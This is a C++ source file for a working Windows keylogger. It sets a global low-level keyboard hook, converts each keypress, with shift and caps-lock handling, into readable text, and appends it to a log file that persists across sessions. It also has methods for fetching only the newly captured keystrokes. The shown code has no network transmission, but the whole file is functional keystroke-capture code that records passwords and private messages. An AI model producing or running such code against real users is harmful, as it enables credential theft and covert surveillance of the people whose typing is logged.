#include "keylogger.h"
#include <iostream>
#include <sstream>

HHOOK Keylogger::hookHandle = NULL;
std::ofstream Keylogger::logFile;
bool Keylogger::isLogging = false;
bool Keylogger::capsLock = false;
bool Keylogger::shiftPressed = false;
std::string Keylogger::logFilePath = "fileKeyLog.txt";
long Keylogger::lastReadPosition = 0;

Keylogger::Keylogger() {
    // Don't clear log file on initialization
    // Keep existing logs from previous sessions
}

Keylogger::~Keylogger() {
    stopLogging();
}

LRESULT CALLBACK Keylogger::KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode >= 0 && wParam == WM_KEYDOWN) {
        KBDLLHOOKSTRUCT* pKeyboard = (KBDLLHOOKSTRUCT*)lParam;
        int vkCode = pKeyboard->vkCode;
        
        // Check shift state
        shiftPressed = (GetKeyState(VK_SHIFT) & 0x8000) != 0;
        
        logKey(vkCode);
    }
    
    return CallNextHookEx(hookHandle, nCode, wParam, lParam);
}

void Keylogger::logKey(int vkCode) {
    std::ofstream file(logFilePath, std::ios::app);
    if (!file.is_open()) return;
    
    switch (vkCode) {
        case VK_SPACE:
            file << " ";
            break;
        case VK_RETURN:
            file << "[Enter]\n";
            break;
        case VK_BACK:
            file << "[Backspace]";
            break;
        case VK_TAB:
            file << "[Tab]";
            break;
        case VK_ESCAPE:
            file << "[Esc]";
            break;
        case VK_CAPITAL:
            capsLock = !capsLock;
            break;
        case VK_LSHIFT:
        case VK_RSHIFT:
        case VK_LCONTROL:
        case VK_RCONTROL:
        case VK_LMENU:
        case VK_RMENU:
        case VK_LWIN:
        case VK_RWIN:
            // Don't log modifier keys
            break;
        case 0x30: // 0
            file << (shiftPressed ? ")" : "0");
            break;
        case 0x31: // 1
            file << (shiftPressed ? "!" : "1");
            break;
        case 0x32: // 2
            file << (shiftPressed ? "@" : "2");
            break;
        case 0x33: // 3
            file << (shiftPressed ? "#" : "3");
            break;
        case 0x34: // 4
            file << (shiftPressed ? "$" : "4");
            break;
        case 0x35: // 5
            file << (shiftPressed ? "%" : "5");
            break;
        case 0x36: // 6
            file << (shiftPressed ? "^" : "6");
            break;
        case 0x37: // 7
            file << (shiftPressed ? "&" : "7");
            break;
        case 0x38: // 8
            file << (shiftPressed ? "*" : "8");
            break;
        case 0x39: // 9
            file << (shiftPressed ? "(" : "9");
            break;
        case VK_OEM_1: // ;:
            file << (shiftPressed ? ":" : ";");
            break;
        case VK_OEM_PLUS: // =+
            file << (shiftPressed ? "+" : "=");
            break;
        case VK_OEM_COMMA: // ,<
            file << (shiftPressed ? "<" : ",");
            break;
        case VK_OEM_MINUS: // -_
            file << (shiftPressed ? "_" : "-");
            break;
        case VK_OEM_PERIOD: // .>
            file << (shiftPressed ? ">" : ".");
            break;
        case VK_OEM_2: // /?
            file << (shiftPressed ? "?" : "/");
            break;
        case VK_OEM_3: // `~
            file << (shiftPressed ? "~" : "`");
            break;
        case VK_OEM_4: // [{
            file << (shiftPressed ? "{" : "[");
            break;
        case VK_OEM_5: // \|
            file << (shiftPressed ? "|" : "\\");
            break;
        case VK_OEM_6: // ]}
            file << (shiftPressed ? "}" : "]");
            break;
        case VK_OEM_7: // '"
            file << (shiftPressed ? "\"" : "'");
            break;
        default:
            // Check if it's a letter
            if (vkCode >= 0x41 && vkCode <= 0x5A) { // A-Z
                char ch = (char)vkCode;
                bool shouldBeUpper = (shiftPressed && !capsLock) || (!shiftPressed && capsLock);
                file << (shouldBeUpper ? ch : (char)tolower(ch));
            }
            break;
    }
    
    file.close();
}

bool Keylogger::startLogging() {
    if (isLogging) return true;
    
    // Write start message to log file
    std::ofstream file(logFilePath, std::ios::app);
    if (file.is_open()) {
        file << "\n[Keylogger started]\n";
        file.close();
    }
    
    hookHandle = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardProc, GetModuleHandle(NULL), 0);
    if (hookHandle == NULL) {
        std::cerr << "Failed to set keyboard hook" << std::endl;
        return false;
    }
    
    isLogging = true;
    std::cout << "[Keylogger started]" << std::endl;
    return true;
}

void Keylogger::stopLogging() {
    if (!isLogging) return;
    
    if (hookHandle != NULL) {
        UnhookWindowsHookEx(hookHandle);
        hookHandle = NULL;
    }
    
    // Write stop message to log file
    std::ofstream file(logFilePath, std::ios::app);
    if (file.is_open()) {
        file << "\n[Keylogger stopped]\n";
        file.close();
    }
    
    isLogging = false;
    std::cout << "[Keylogger stopped]" << std::endl;
}

std::string Keylogger::getLogs() {
    std::ifstream file(logFilePath);
    if (!file.is_open()) return "";
    
    std::stringstream buffer;
    buffer << file.rdbuf();
    file.close();
    
    std::string logs = buffer.str();
    
    // Don't clear the file - keep logs for viewing
    // clearLogs();
    
    return logs;
}

std::string Keylogger::getNewLogs() {
    std::ifstream file(logFilePath);
    if (!file.is_open()) return "";
    
    // Get file size
    file.seekg(0, std::ios::end);
    long fileSize = file.tellg();
    
    // If no new data, return empty
    if (fileSize <= lastReadPosition) {
        file.close();
        return "";
    }
    
    // Read only new data from last position
    file.seekg(lastReadPosition, std::ios::beg);
    std::stringstream buffer;
    buffer << file.rdbuf();
    file.close();
    
    // Update last read position
    lastReadPosition = fileSize;
    
    return buffer.str();
}

void Keylogger::clearLogs() {
    std::ofstream file(logFilePath, std::ios::trunc);
    file.close();
    lastReadPosition = 0;
}
